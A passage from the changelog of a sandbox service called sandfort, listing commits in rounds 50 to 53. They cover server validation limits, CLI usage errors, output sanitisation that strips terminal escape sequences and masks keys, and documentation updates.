  - Parsing of bodies above `OFFLOAD_BYTES` (64 KiB) runs on a thread of its own `GUARD_LIMITER`
    (`GUARD_WORKERS` = 4), not from the shared default thread pool used by the routes.
  - A websocket handshake with NUL or a lone surrogate in the path or query is closed before
    accept; a comment in the code states that the close code is only advisory, because the server turns a close
    before accept into a handshake rejection (HTTP 403), so the client does not see 1008.
  - `CreateApiKeyRequest.sandbox_labels` goes through `check_label_keys()`: a label key made only of
    invisible characters or with a control character is 422 `VALIDATION_ERROR`, and nothing is stored.
  - Changed files: `src/sandfort/api/text_guard.py`, `src/sandfort/api/schemas/api_keys.py`,
    `tests/test_api_names_r53.py`, `tests/test_api_strings_r53.py`.
- **Test: the text details expectation shows actual non-ASCII characters** (8aab497):
  only `tests/test_cli_r50f.py`, no code change; `json.dumps(..., ensure_ascii=False)` in the
  compact form comparison, so the test matches the display from 7935b4c.
- **Documentation: round 53 contract** (ef8bb32): only
  `marketing/pilot/beta-connect-guide.md` and `CHANGELOG.md`, no code change.
  - Guide, sanitizer: the snapshot, volume, key and members displays, `preview`, `cmd start` and `cmd kill`
    are covered (the sentence saying they are not was removed); exact exceptions: the one-time secret of `key create`
    and the preview token, and snapshot build log lines under the program output policy.
  - Guide, CLI: a name made of invisible characters is empty; `cp` empty paths and the wrong shape of
    endpoints are usage errors (exit 2), other `cp` errors 125; the `NOT_FOUND:` prefix in the
    text for a missed name; the message about whitespace around an integer; `login` rejects an overlong key
    (512) and prompt input that is not UTF-8; validation messages up to 600 characters; actual characters in
    text details.
  - Guide, server: NUL and a lone surrogate (path, query, keys and values of the JSON body) are 422
    with a location, except NUL in `stdin`; depth limit 64; U+FFFD for stored surrogates in JSON and
    streams; boolean values rejected on numeric fields; visible key names and label
    keys; usage `to` not after `from` is 422 `UNPROCESSABLE`; upper bound of clone `depth`;
    a mismatch of `size_bytes` and `Content-Length` is 422 `UNPROCESSABLE`.
  - Guide, CI: next to the snippet with the label filter, one sentence pointing to the note about labels
    and saying that a filter with the raw value still matches.
  - `CHANGELOG.md`: this round and the real hash (00a21c8) of the previous documentation item.
- **Documentation: final addition to round 53** (14dd64f): only
  `marketing/pilot/beta-connect-guide.md` and `CHANGELOG.md`, no code change.
  - Guide, request text guard: the body is parsed only when the raw bytes contain a NUL byte or a
    `\u` escape for NUL or a surrogate; the depth rule applies to those bodies; every other body is parsed by the
    framework (a too-deep body on a route that reads a JSON body is 400 `HTTP_400`); own small thread
    limit; rejected websocket handshake (the client sees a rejected handshake, not a close code);
    label keys when creating an API key (422).
  - `CHANGELOG.md`: items for 61e9804 and 8aab497 and the real hash (ef8bb32) of the previous
    documentation item.

#### Round 52 (after tag `v0.1.0-beta.51`)
All items were committed to main after commit `e508830` (round 51), in commit order: two
server fixes, two CLI fixes, documentation and two post-review fixes (one
server, one CLI). Each is derived from the diff of the named
commit. The spec `openapi/sandfort.v1.json` was regenerated in 6e67de0 and de3e27f (7af1f4b does not
change it); the new
`tests/test_api_limits_r52.py` (de3e27f) has the test `test_committed_openapi_spec_matches_a_fresh_render`
which ties the committed spec to a fresh render of the schema.
- **Server: the request `resources` rejects unknown fields; stale claims from round 30** (6e67de0):
  changes in `src/sandfort/api/schemas/sandboxes.py`, `openapi/sandfort.v1.json`,
  `tests/test_cli_r30.py`, `tests/test_cli_r30o.py` and `tests/test_cli_rm_create.py`.
  - `ResourceSpecRequest` (the `resources` body on create) has `extra="forbid"` like every other
    request model: an unknown field is a 422 that names it, not a silently dropped value. The spec gets
    `additionalProperties: false` for that schema.
  - Three older CLI tests were adapted to the behavior introduced by rounds 50 and 51: successful json output
    collapses whitespace (`error_reason` without a trailing space), a value without control sequences
    (`boom red end`, `demo`) and a single json document `{"error": ..., "processed": [...]}` on
    partial failure of `sandbox rm`. There is no CLI code change in this commit.
  - Changed files: `src/sandfort/api/schemas/sandboxes.py`, `openapi/sandfort.v1.json`,
    `tests/test_cli_r30.py`, `tests/test_cli_r30o.py`, `tests/test_cli_rm_create.py`.
- **Server: 422 instead of 500 for `since` in logs, the `max_vcpus` quota and the `from`/`to` edges in audit**
  (de3e27f): changes in `src/sandfort/api/routes/sandbox_logs.py`, `routes/audit.py`,
  `schemas/orgs.py` and `openapi/sandfort.v1.json`, new `tests/test_api_limits_r52.py`.
  - `GET /v1/sandboxes/{id}/logs?since=` has an exclusive upper bound `SINCE_LIMIT_S` =
    253402300800 (10000-01-01T00:00:00Z): `datetime` does not go beyond year 9999, so a larger epoch
    overflowed the conversion and the response was 500. It is now 422 with `loc` `["query", "since"]`
    (`1e300` and `inf` as well); the largest value that converts is accepted.
  - `max_vcpus` in the org quota body (`QuotaLimitsBody`) has an upper bound
    `MAX_QUOTA_VCPUS` = 1000 (`MAX_CPU_MILLICORES // 1000`, a test checks that it matches the
    per-sandbox limit) and `allow_inf_nan=False`: `Infinity`, `-Infinity`, `NaN` and a literal such as
    `1e309` that parses to infinity are 422 instead of 500. The values `0.5` and 1000 are stored and
    read back.
  - `from` and `to` on `GET /v1/audit-events` and `/export` go through an `AfterValidator` (`_utc_bound()`):
    a value with a zone that falls outside the range of years 1 to 9999 when converted to UTC
    (`9999-12-31T23:00:00-23:00`, `0001-01-01T00:00:00+23:00`) is a 422 with `loc` `["query", "from"]`
    or `["query", "to"]` and the message `datetime is out of range once converted to UTC`; previously
    an `OverflowError` produced 500. A value without a zone is still read as UTC; `export` still
    rejects a `to` that is not after `from` (422 `UNPROCESSABLE`). The helper `_utc()` was moved above the
    routes and `_bounded_verifier()` was reformatted without a behavior change.
  - `openapi/sandfort.v1.json` was regenerated: `maximum: 1000.0` for `max_vcpus` and
    `exclusiveMaximum: 253402300800` for `since`.
  - Changed files: `src/sandfort/api/routes/sandbox_logs.py`, `src/sandfort/api/routes/audit.py`,
    `src/sandfort/api/schemas/orgs.py`, `openapi/sandfort.v1.json`,
    `tests/test_api_limits_r52.py` (new).
- **CLI: empty arguments are usage errors everywhere, without a traceback** (ddb3897): changes in
  `cli/src/sandfort_cli/cmd_cmd.py`, `keys.py`, `members.py`, `sandboxes.py` and `snapshot.py`, new
  `tests/test_cli_r52c.py`.
  - An empty or whitespace-only reference, name or id is a usage error (`must not be empty`,
    exit 2) before any request, on commands that did not previously check this: the name of `sandbox
    create`; the reference of `sandbox get`, `stop`, `start`, `reset` and every reference of `sandbox rm`;
    the sandbox of `cmd start` and `preview`; the sandbox, session and command (`reject_empty_ids()`) of `cmd logs`
    and `cmd kill`; the name of `key create` and every id of `key revoke`; the display name of `members add`; the image
    and `--name` of `snapshot register` and the id of `snapshot export`.
  - Repeated metavars became constants (`NAME_METAVAR`, `KEY_ID_METAVAR`,
    `DISPLAY_NAME_METAVAR`, `IMAGE_METAVAR`, `SESSION_METAVAR`, `COMMAND_METAVAR`); the message
    text does not change.
  - Changed files: `cli/src/sandfort_cli/cmd_cmd.py`, `cli/src/sandfort_cli/keys.py`,
    `cli/src/sandfort_cli/members.py`, `cli/src/sandfort_cli/sandboxes.py`,
    `cli/src/sandfort_cli/snapshot.py`, `tests/test_cli_r52c.py` (new).
- **CLI: one validation line, notes for truncated collections and refinements for cp, preview, login and the
  integer parser** (abbc30c): changes in `cli/src/sandfort_cli/cmd_cmd.py`, `cp_cmd.py`,
  `output.py` and `sandboxes.py`, new `tests/test_cli_r52g.py`.
  - The text validation error line writes the list of `location: message` pairs once
    (`api_error_text()`, `validation_head()`): the server message repeats the first pair and ends with
    `(and N more)`, so the CLI keeps only the base of the message (`request validation failed`) and after it
    prints the pairs (at most five, then `and N more`); other `details` keys go in parentheses. A message
    that does not repeat the location of the first pair stays whole. Nothing is changed under `--json`.
  - A truncated collection in text no longer prints the raw pair `<key>_beyond_cap`: the note `and N
    more` goes inside the closed parenthesis of the value (`_entry_text()`), and for a truncated `details` itself after
    the pairs. `relay_mapping()` returns the retained entries separately from the counter (`RelayedEntry`,
    `RelayedMapping`); the json shape with the adjacent field is the same.
  - `preview` checks the port range 1024 to 65535 (`MIN_PREVIEW_PORT`, the range from
    `MintPreviewTokenRequest.port` in the spec); previously the lower bound was 1.
  - `login` rejects an invalid API key before sending and before saving (`check_configured_key()` in
    `reject_bad_login_input()`): usage error, exit 2, the key is not printed.
  - The integer parser (`parse_whole_number()`) accepts only ASCII digits with an optional leading minus
    (`WHOLE_NUMBER_RE`); `+5`, spaces around the number, `1_000` and digits of other scripts are rejected even though
    `int()` accepts them. A number over the digit limit of `int()` also gives the same usage error.
  - `cp`: a download whose parent path is a file reports `destination <path> is not a
    directory` (`existing_ancestor()`), and a remote directory without `-r` reports `<path> is a
    directory; use -r for directories` instead of the SDK response error (`InvalidResponseError` with
    `use download_dir`; other such errors still propagate).
  - Changed files: `cli/src/sandfort_cli/cmd_cmd.py`, `cli/src/sandfort_cli/cp_cmd.py`,
    `cli/src/sandfort_cli/output.py`, `cli/src/sandfort_cli/sandboxes.py`,
    `tests/test_cli_r52g.py` (new).
- **Documentation: round 52 error contract, 422 limits and a note for CI** (3f5b6d4): only `marketing/pilot/beta-connect-guide.md` and `CHANGELOG.md`, no
  code change.
  - Guide, error contract: three inputs that now give 422 instead of 500 (`since` in logs,
    the quota `max_vcpus` including non-finite values, `from`/`to` at the edge of the range) with
    documented limits; the upper bounds of the org quota next to the other limits; the list
    `details.errors` (`type`, `loc`, `msg`) belongs only to the code `VALIDATION_ERROR`, and the list `names`
    remains only for environment variable names and reserved label names; one sentence about
    an integer literal longer than the parser limit (status 400, code `HTTP_400`, message `There was
    an error parsing the body`): derived from reading the code (body handling in FastAPI and
    `src/sandfort/api/errors.py`), not run and has no dedicated test in the repository.
  - Guide, CLI: empty arguments are usage errors on all commands from round 52, one validation line,
    `and N more` in text for truncated collections, `login` rejects an invalid key before
    saving, the `preview` port range 1024 to 65535, only ASCII digits for integers, `cp` messages.
  - Guide, note for CI: json successful output masks query-like values in labels and collapses
    whitespace, so a label written through the CLI does not come back identical through the CLI; the SDK returns the stored value
    unchanged (store the URL without a query or read through the SDK).
  - Guide, wording fix: color sequences in forwarded program output reach the screen only
    when stdout is a terminal (`typer.echo` strips them from redirected output). The second requested
    fix (control characters in usage errors as visible escape sequences) was not written:
    the code strips them (`sanitise_usage_error()`, `echo_value()`), so the guide still says
    that they are stripped.
  - `CHANGELOG.md`: this round and the real hash (e508830) of the previous documentation item.
- **Server: `from` and `to` on the usage report share the bound with the audit routes** (7af1f4b): changes
  in `src/sandfort/api/routes/audit.py` and `routes/usage.py`, additions in `tests/test_api_limits_r52.py`.
  - `GET /v1/org/usage` accepted `from` and `to` without a bound: a value with a zone that falls outside the range of years 1 to 9999
    when converted to UTC was not covered by the check from de3e27f. It is now 422
    with `loc` `["query", "from"]` or `["query", "to"]`, as on the audit routes.
  - `audit.py` exposes the required variants `RequiredFrom` and `RequiredTo` (the same `AfterValidator`
    `_utc_bound`); `usage.py` uses them, so its own helper `_utc()` was removed. A value without a
    zone is still read as UTC, and a `to` that is not after `from` is still 422 (`the period end must
    be after its start`). The spec was not changed.
  - Changed files: `src/sandfort/api/routes/audit.py`, `src/sandfort/api/routes/usage.py`,
    `tests/test_api_limits_r52.py`.
- **CLI: empty sandbox references on `exec`, `snapshot create`, `cp` and `shell`, help text for
  `login` and stale claims from rounds 48 to 51** (d8c308f): changes in
  `cli/src/sandfort_cli/exec_cmd.py`, `snapshot.py`, `cp_cmd.py`, `shell_cmd.py` and `sandboxes.py`,
  new `tests/test_cli_r52i.py`.
  - An empty or whitespace-only sandbox reference is a usage error (`must not be empty`, exit 2)
    before any request and without a traceback, using the same helper `reject_empty_name()` as in ddb3897:
    `exec`; the sandbox argument of `snapshot create` (previously only the name was checked); the remote part of the
    path in `cp` (both sides); `shell`, where the check comes before the interactive terminal check. With
    this, every sandbox reference in the CLI is covered. An empty `cp` reference `:/path` is a
    local path (the rule is as in scp), so the whitespace-only check applies.
  - The help text for `login` also lists the rejection of an invalid API key (a space inside the key, a
    control character or a non-ASCII character) as a usage error.
  - Older claims in `tests/test_cli_r48.py`, `test_cli_r50d.py`, `test_cli_r51d.py` and
    `test_cli_r51h.py` were updated to the behavior of rounds 50 to 52 (ten changed lines in
    four modules; the task counted them as fifteen): the `preview` port range 1024 to 65535 (message text
    and the valid port example), port 8080 instead of 80 in the `--ttl` cases so that
    `--ttl` is what is checked, the truncated list text `and N more` instead of the raw `<key>_beyond_cap` (json
    keeps the adjacent field), and a test key without spaces because `login` now rejects a key with a
    space before any request. The intent of the tests is unchanged.
  - Changed files: `cli/src/sandfort_cli/exec_cmd.py`, `cli/src/sandfort_cli/snapshot.py`,
    `cli/src/sandfort_cli/cp_cmd.py`, `cli/src/sandfort_cli/shell_cmd.py`,
    `cli/src/sandfort_cli/sandboxes.py`, `tests/test_cli_r48.py`, `tests/test_cli_r50d.py`,
    `tests/test_cli_r51d.py`, `tests/test_cli_r51h.py`, `tests/test_cli_r52i.py` (new).
- **Documentation: final round 52 fixes** (00a21c8):
  only `marketing/pilot/beta-connect-guide.md` and `CHANGELOG.md`, no code change.
  - Guide: the sentence about empty arguments names exactly which commands are covered (including
    `exec`, `snapshot create`, `cp` and `shell`); the statement about 422 at the date edge also covers the `from`/`to` of
    the usage report; one sentence saying that the `and N more` note at the end of the outer list
    also counts entries cut from the inner lists.
  - `CHANGELOG.md`: fixed the command name (`members add`) and wrote the real hash (3f5b6d4)
    of the previous documentation item.

#### Round 51 (after tag `v0.1.0-beta.50`)
All items were committed to main after commit `a70e5b0` (round 50), in commit order:
four CLI fixes, one server fix, documentation and two post-review fixes (one
server, one CLI). Each is derived from the diff of the named
commit. The spec `openapi/sandfort.v1.json` was regenerated in e1984e3 (ca863a3 did not
change it); the same commit adds a test that ties the committed spec to a fresh render of the schema.
- **CLI: clean errors for an oversized timeout, bad copy targets, empty names and invalid
  keys** (3d77fac): changes in `cli/src/sandfort_cli/config.py`, `cp_cmd.py`, `exec_cmd.py`,
  `output.py`, `snapshot.py` and `volume.py`, new `tests/test_cli_r51.py`.
  - `exec --timeout` has an upper bound of 3600 s (`MAX_TIMEOUT_S`, the default server limit
    `SANDFORT_MAX_EXEC_TIMEOUT_S`): a larger value is the usage error `must be a whole number from 1
    to 3600`, exit 2, before sending. If the socket still cannot accept the value (`OverflowError`),
    the CLI reports `timeout is too large; pass -t/--timeout from 1 to 3600`.
  - `cp` without `-r` checks the local download destination before the first request (`check_download()`):
    a directory that does not exist or is not writable gives a CLI error (`destination directory <path>
    does not exist`, or `is not writable`). A write error after the download has started
    reports `cannot write <target>: <reason>` and deletes the temporary file.
  - An empty or whitespace-only name is a usage error (`must not be empty`, exit 2) before any
    request (`reject_empty_name()`, first applied to `snapshot create` and `volume create`).
  - A configured API key that cannot go into the `Authorization` header (a space inside the key,
    a control or non-ASCII character) is a usage error, exit 2 (`check_configured_key()`). The message
    names only the source (`SANDFORT_API_KEY` or `api_key in <profile path>`); the key is not printed.
  - A response body that is nested too deeply or cannot be parsed is treated as a response without a server
    envelope (`install_body_guards()`): `HTTP_<status>` for an error, otherwise
    `InvalidResponseError`, never a traceback. A `details` that is not an object (a string or a list) is kept
    and printed as `details=<value>` (`details_text()`).
  - Changed files: `cli/src/sandfort_cli/config.py`, `cli/src/sandfort_cli/cp_cmd.py`,
    `cli/src/sandfort_cli/exec_cmd.py`, `cli/src/sandfort_cli/output.py`,
    `cli/src/sandfort_cli/snapshot.py`, `cli/src/sandfort_cli/volume.py`,
    `tests/test_cli_r51.py` (new).
- **CLI: tail checks in the matching view, masking between phases, the class of default-ignorable
  characters and gentler stripping in the display** (fbdf979): changes in
  `cli/src/sandfort_cli/sanitise.py`, new `tests/test_cli_r51b.py`.
  - Query masking (`?k=***`) requires a url context (`mask_queries()`): a scheme or `//`, a path,
    a host with a dot, a host with a port or brackets, or ASCII text (or nothing) before the `?` followed
    by `key=`. A question mark in prose (a word, CJK or Thai text) is left untouched.
  - The matching view uses the Unicode property `Default_Ignorable_Code_Point` (assigned and unassigned
    code points, `DEFAULT_IGNORABLE`) together with the categories Cf, Mn and Me and explicit lists. The view
    also skips spaces and delimiters inside terminal sequences.
  - The display strips only truly invisible format characters. Format characters that draw something
    stay (`DISPLAY_KEPT_FORMAT`): Arabic number and end-of-ayah signs (U+0600 to U+0605, U+06DD, U+0890,
    U+0891, U+08E2), the Syriac abbreviation mark (U+070F), Kaithi number signs and the layout controls
    of Egyptian hieroglyphs. A valid emoji tag sequence (black flag, two to eight tag letters or
    digits, cancel tag; `TAG_FLAG_SEQUENCE_RE`) keeps its tag characters, any other tag character
    is stripped. The filler list also covers the unassigned block of specials (U+FFF0 to
    U+FFFB) and unassigned tag-block ranges.
  - Tail discarding looks for the last token in the matching view, so a character or joiner between
    two slashes does not save the url. Discarding is limited to 256 characters
    (`MAX_TAIL_TOKEN_CHARS`): long text without spaces and with two dots keeps a cleaned beginning.
  - The copy for key masking decodes percent sequences up to four rounds (`%255F` is `%5F` after
    one, `_` after two rounds) and masks on the original range (`decode_mapped()`); a partial
    key at the cut is also recognized when encoded multiple times.
  - A terminal string sequence (OSC, DCS, SOS, PM, APC) that never terminates swallows the rest of the
    text; the text before it is treated as cut off (`strip_terminal()`). The credential, query and fragment
    masks run before whitespace collapsing (`mask_credentials()`).
  - Changed files: `cli/src/sandfort_cli/sanitise.py`, `tests/test_cli_r51b.py` (new).
- **CLI: successful output is sanitized, and `exec` strips dangerous terminal sequences** (3db903b):
  changes in `cli/src/sandfort_cli/exec_cmd.py`, `output.py` and `sandboxes.py`, new
  `tests/test_cli_r51c.py`.
  - Successful output of sandbox commands goes through the sanitizer (`shown()`, `clean_strings()`): the table
    (`sandbox list`), the field display (a single sandbox), the `--json` sandbox object (every string and every
    key; numbers, booleans and `null` keep their type, a level deeper than 32 becomes `…`, keys that
    collide get the suffix `#<n>`), `sandbox isolation` and the id printed by `sandbox rm`. Values
    are cut only at the raw limit of 2000 characters; labels and the failure reason in the table are still cut at 32.
    The snapshot, volume, key and member displays are not covered.
  - `InvalidResponseError` messages quote the bad value with `repr`; every quoted literal is
    turned back into the string it represents, sanitized and rewritten (`clean_repr_literals()`), so a key
    split by an escape byte does not pass as plain text.
  - `exec` forwards the program's stdout and stderr through `strip_dangerous_terminal()`: it strips
    OSC (including the clipboard write), DCS, SOS, PM and APC, in 7-bit and 8-bit form; a sequence without
    an end runs to the next `ESC` or to the end of the text. Everything else, including CSI, stays as the
    program wrote it, and nothing is masked. `shell` was not changed: `write_output` writes the bytes
    of the remote terminal without filtering.
  - Changed files: `cli/src/sandfort_cli/exec_cmd.py`, `cli/src/sandfort_cli/output.py`,
    `cli/src/sandfort_cli/sandboxes.py`, `tests/test_cli_r51c.py` (new).
- **CLI: metavar everywhere, rejection of empty ids, a single json document and clean truncated collections**
  (46c30ad): changes in `cli/src/sandfort_cli/cmd_cmd.py`, `cp_cmd.py`, `members.py`, `output.py`,
  `sandboxes.py`, `shell_cmd.py`, `snapshot.py` and `volume.py`, new `tests/test_cli_r51d.py`.
  - Positional arguments of all remaining commands are written in angle brackets (`<source>`,
    `<destination>`, `<snapshot-id>`, `<volume-id>`, `<user-id>`, `<email>`, `<image>`,
    `<spec-file>` and others), and integer options have the metavar `INTEGER`. The `sandbox create` options
    (`--auto-stop`, `--auto-delete`, `--cpu-millicores`, `--memory-mib`, `--disk-gib`),
    `cmd start --timeout` (1 to 3600) and `preview --ttl` (60 to 604800) are accepted as text and
    go through `parse_whole_number()`, so the error has the same message as the others. A negative integer
    as a positional argument of `preview` reaches the check instead of being an unknown option
    (`accepts_negative_numbers`).
  - An empty id is a usage error (`must not be empty`, exit 2) before the request: the snapshot and
    volume id, the email and the user id (`reject_empty_name()`).
  - A truncated collection stays clean (`relay_value()`): a list or map over 50 entries is cut to 50
    with no marker entry inside. The count of discarded entries is the adjacent field `<key>_beyond_cap` next to the truncated
    value in `details`, or `details_beyond_cap` in the error object when `details` itself is truncated; the text
    line says `and N more`. This changes the `{"…": "<n> more"}` marker from round 50.
  - The list of validation errors (`details.errors`) in the text line is written as readable pairs
    `location: message`, at most five, then `and N more` (`validation_summary()`); the location is joined
    with dots. Under `--json` the list is unchanged.
  - A partial failure of `sandbox rm` under `--json` gives a single document `{"error": {...}, "processed":
    [...]}` instead of two (`extras` in `cli_errors()` and `ref_errors()`); the key `processed` exists only
    when something was processed.
  - The fragment mask does not eat the closing parenthesis that typer writes in the message `unexpected extra
    argument (<value>)`.
  - Changed files: `cli/src/sandfort_cli/cmd_cmd.py`, `cli/src/sandfort_cli/cp_cmd.py`,
    `cli/src/sandfort_cli/members.py`, `cli/src/sandfort_cli/output.py`,
    `cli/src/sandfort_cli/sandboxes.py`, `cli/src/sandfort_cli/shell_cmd.py`,
    `cli/src/sandfort_cli/snapshot.py`, `cli/src/sandfort_cli/volume.py`,
    `tests/test_cli_r51d.py` (new).
- **Server: upper bounds of sandbox integer fields give 422 instead of 500** (ca863a3): changes in
  `src/sandfort/api/schemas/sandboxes.py`, new `tests/test_api_limits_r51.py`.
  - A value from 2**31 upward reached the database and the response was 500 `INTERNAL`. It is now 422
    `VALIDATION_ERROR`, and `details.errors` names the field in `loc`.
  - New schema bounds (above the configurable per-sandbox maximums, which the service still enforces):
    `auto_stop_minutes` and `auto_delete_minutes` up to 525600 on create and update (the lower bound -1
    stays); `cpu_millicores` up to 1000000, `memory_mib` up to 16777216 and `disk_gib` up to 1048576 on
    create (`resources`, new class `ResourceSpecRequest`) and resize.
  - The OpenAPI spec was not regenerated in this commit; it was regenerated in the next server fix
    (e1984e3, see below), which also ties it to a fresh render with a test.
  - Changed files: `src/sandfort/api/schemas/sandboxes.py`, `tests/test_api_limits_r51.py`
    (new).
- **Documentation: round 51 sanitizer, error contract and integer field limits**
  (a24649e): only `marketing/pilot/beta-connect-guide.md` and
  `CHANGELOG.md`, no code change.
  - Guide: the sanitizer section describes sanitized successful output of sandbox commands, a display
    that keeps visible format characters and valid emoji tag sequences, a matching view by the property
    `Default_Ignorable_Code_Point`, query masking only with a url context and the forwarding rule for
    `exec` (dangerous sequences stripped, program content unmasked) and `shell` (no filtering).
  - Guide: the error contract describes clean truncated collections with the adjacent field `_beyond_cap`,
    readable location and message pairs for validation in text, a single json document on partial
    failure of `sandbox rm`, empty ids as usage errors and the upper bound of `exec --timeout`.
  - Guide: a recommendation that scripts read `key_status`, one sentence about the request id on errors
    outside `login` (from the server envelope, `null` when the request was not sent or the response is not an envelope)
    and the new upper bounds of integer fields with a 422 response.
  - `CHANGELOG.md`: this round and the real hash (c328e95) of the previous documentation item.
- **Server: org quota bounds, a regenerated spec and a test that ties it to the schema**
  (e1984e3): changes in `src/sandfort/api/schemas/orgs.py`, `openapi/sandfort.v1.json` and
  `tests/test_api_limits_r51.py`.
  - The org quota body (`QuotaLimitsBody`) has upper bounds like the sandbox fields:
    `max_memory_mib` up to 16777216, `max_disk_gib` up to 1048576 and `max_sandboxes` up to 1000000
    (`MAX_QUOTA_MEMORY_MIB`, `MAX_QUOTA_DISK_GIB`, `MAX_QUOTA_SANDBOXES`; the first two reuse the
    constants from `schemas/sandboxes.py`). A larger value is 422 instead of 500.
  - `openapi/sandfort.v1.json` was regenerated: it contains the new `maximum` values (`auto_stop_minutes`,
    `auto_delete_minutes`, `cpu_millicores`, `memory_mib`, `disk_gib`, quotas) and the new schema
    `ResourceSpecRequest`, which `resources` references on create. This makes the
    previous state from the ca863a3 item, in which the committed spec lagged behind the schema, outdated.
  - The new test `test_committed_openapi_spec_matches_a_fresh_render` compares the committed spec with a fresh
    render (`render_spec(build_document())`); a stale spec fails the test with the instruction
    `python -m sandfort.api.openapi`.
  - Changed files: `src/sandfort/api/schemas/orgs.py`, `openapi/sandfort.v1.json`,
    `tests/test_api_limits_r51.py`.
- **CLI: carried request id on a name miss, filtered `cmd logs` and post-review cleanups**
  (b55cb2b): changes in `cli/src/sandfort_cli/cmd_cmd.py`, `config.py`, `output.py`, `refs.py`,
  `sandboxes.py`, `sanitise.py`, `snapshot.py` and `volume.py`, new `tests/test_cli_r51h.py`, plus
  fixes to `tests/test_cli_r48.py`, `tests/test_cli_r50.py`, `tests/test_cli_r50d.py` and
  `tests/test_cli_r50f.py`.
  - Stale claims in tests: `test_cli_r50d.py` expects the message `from 1 to 3600` for
    `exec --timeout`; `test_cli_r50.py` and `test_cli_r50f.py` check clean truncated collections
    (`relay_value()`, the adjacent field `_beyond_cap`, no marker entry) instead of the old marker;
    `test_cli_r48.py` gets hostile shapes for passes added after round 48 (percent sequences,
    query context, string sequences without an end, combining characters).
  - A sandbox name miss carries the request id: `SandboxNameNotFound` takes `request_id` from the SDK's
    `NotFound` (the id of the last list response in which the name was searched), so it is carried by the json error
    (`request_id`) and by the tail of the text line. Test: `test_a_name_miss_carries_the_request_id_of_the_list_reply`.
  - `cmd logs` (following and paging) passes program output through the same filter as `exec`
    (`echo_event()` calls `strip_dangerous_terminal()`): OSC (including the clipboard write), DCS,
    SOS, PM and APC are stripped, the rest stays. `shell` is still unfiltered.
  - The parenthesis in the fragment mask belongs to the sanitizer: `FRAGMENT_RE` is now defined in
    `sanitise.py` and excludes the closing parenthesis from the fragment, so it stays in the message; `output.py` no longer replaces
    a module attribute (`FRAGMENT_KEEPING_PAREN_RE` and the replacement in
    `install_angle_arguments()` were removed), so sanitization does not depend on import order.
  - LOW cleanups: the empty-name hint is `<name>` (`reject_empty_name()` in `snapshot create` and
    `volume create`); a json error body whose `details` is not an object keeps the error type of the actual status
    (`raw_details_error()` instead of `raw_details_conflict()`: 404 `NOT_FOUND` is `NotFound`, 503
    `ServiceUnavailable`, 409 `Conflict`); truncation inside a nested list counts toward the discarded count
    (`_relay_list()`); `sandbox rm --json` prints the processed refs even after an unexpected exception
    (`finally` in `rm`); dead code for collections removed from `clean_value()` (now scalar only; collections
    are walked by `relay_value()`).
  - Changed files: `cli/src/sandfort_cli/cmd_cmd.py`, `cli/src/sandfort_cli/config.py`,
    `cli/src/sandfort_cli/output.py`, `cli/src/sandfort_cli/refs.py`,
    `cli/src/sandfort_cli/sandboxes.py`, `cli/src/sandfort_cli/sanitise.py`,
    `cli/src/sandfort_cli/snapshot.py`, `cli/src/sandfort_cli/volume.py`,
    `tests/test_cli_r51h.py` (new), `tests/test_cli_r48.py`, `tests/test_cli_r50.py`,
    `tests/test_cli_r50d.py`, `tests/test_cli_r50f.py`.
- **Documentation: round 51 review leftovers** (e508830):
  only `marketing/pilot/beta-connect-guide.md` and `CHANGELOG.md`, no code change.
  - `CHANGELOG.md`: the round header and the ca863a3 item no longer claim that the spec lags behind the schema; new
    items for e1984e3 and b55cb2b; the real hash (a24649e) of the previous documentation item.
  - Guide: the sentence about the request id on a name miss describes the actual mechanism (the id of the last
    list response, not the error envelope); `cmd logs` strips dangerous terminal sequences like
    `exec`, while `shell` carries raw bytes deliberately; one sentence about the contract of json successful output
    (whitespace is collapsed, query-like values in labels are masked).

#### Round 50 (after tag `v0.1.0-beta.49`)
All items were committed to main after commit `24a2b39` (round 49), in commit order:
five CLI fixes and two documentation items. Each is derived from the diff of the named commit.
There is no spec regeneration in this round.
- **CLI: sanitiser as a shared module, applied to every command and to typer text errors**
  (dba3a42): new `cli/src/sandfort_cli/sanitise.py`, changes in `cli/src/sandfort_cli/main.py`,
  `cli/src/sandfort_cli/output.py` and `cli/src/sandfort_cli/sandboxes.py`, new `tests/test_cli_r50.py`.
  - The sanitiser's text helpers were moved from `sandboxes.py` to `sanitise.py`; `output.py`
    uses them for all commands, not only for login.
  - The text error line (`describe_error()`) and the json error object (`error_payload()`)
    clean everything the server said: the code (up to 100 characters), the message, `details` (keys and values,
    at most 50 entries, depth up to 4 levels), the request id (up to 128 characters) and the fields of the failed sandbox
    (`sandbox_id`, `state`, `error_reason`, `error_code`). Hint lines go through the same
    sanitiser.
  - The CLI's own messages go through a lighter pass (`scrub_local()`): control characters are removed
    and the key is masked; the text is cut to 2000 characters.
  - Text usage errors printed by typer itself (`unexpected extra argument`, `No such
    command`, `No such option`) go through the same sanitiser before printing (`sanitise_usage_error()`):
    a key given by mistake is masked, control characters are removed, the message is cut to 600 characters.
  - Changed files: `cli/src/sandfort_cli/sanitise.py` (new), `cli/src/sandfort_cli/main.py`,
    `cli/src/sandfort_cli/output.py`, `cli/src/sandfort_cli/sandboxes.py`,
    `tests/test_cli_r50.py` (new).
  - Server messages in the shared error display (text line and json object) are cut to
    the default transport limit of 300 characters and reduced to a single line (whitespace is collapsed) from
    this first commit of round 50. The higher limit of 600 characters applies only to transport errors and
    the failed sandbox message.
- **CLI: masking before stripping, a single class of invisible characters and a cut exception tied to
  the path** (4a534b2): changes in `cli/src/sandfort_cli/sanitise.py`, new `tests/test_cli_r50b.py`.
  - The key and userinfo are masked before terminal control sequences are removed, not only after
    it, and they look through invisible and control characters (`_tolerant_sub()`): an escape byte in front of
    the marker or key no longer hides the secret or eats its first character.
  - A single definition of an invisible character (`is_invisible()`) serves removal and every match
    of the key and userinfo: Unicode categories Cf, Mn and Me plus code points that the categories miss
    (soft hyphen, Hangul fillers, blank braille, variation selectors, tag characters).
    `FORMAT_CHARS_RE` was replaced.
  - The cut exception for a token with a full authority applies only up to the last slash: a
    credential pair (colon) in the last path segment is discarded, while a long path without a
    colon stays whole.
  - Changed files: `cli/src/sandfort_cli/sanitise.py`, `tests/test_cli_r50b.py` (new).
- **CLI: the configured url rejects control characters, strips userinfo, and the check at creation never
  gives a traceback** (c9c390d): changes in `cli/src/sandfort_cli/config.py` and
  `cli/src/sandfort_cli/sandboxes.py`, new `tests/test_cli_r50c.py`.
  - A configured base url with a control character anywhere (userinfo, path, query) is rejected as
    `a control character in the url` (usage error).
  - Userinfo in the configured url (`SANDFORT_BASE_URL` or `base_url` from the profile) is stripped before
    the client is built (`strip_userinfo()`), because it would replace the API key with a Basic header;
